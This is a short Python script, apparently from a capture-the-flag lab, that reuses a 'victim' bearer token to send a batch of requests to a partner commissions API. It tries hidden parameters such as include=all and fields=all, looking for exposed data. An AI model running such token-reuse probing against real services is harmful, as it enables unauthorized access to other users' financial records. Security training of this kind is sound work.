import json,urllib.request,urllib.error,time
BASE="https://48eae58e12c44c6a025b.ctfbox.net"
tok=open("victim_token_new.txt").read()
def call(path,method="GET",body=None):
    h={"Authorization":"Bearer "+tok,"Accept":"application/json"}
    d=None
    if body is not None:
        d=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=d,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=25) as x: return x.status,x.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return "ERR",str(e)
tests=[
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&detail=1",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&full=1",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&include=settlement",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&include=all",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&expand=1",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&verbose=1",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&fields=all",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&format=full",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&list_ref=1",
 "/api/partner/v1/commissions?partner=PA-3RYPFXUC&statements=full",
]
for p in tests:
    s,b=call(p); print(f"### {p}\n{s} {b[:400]}\n")
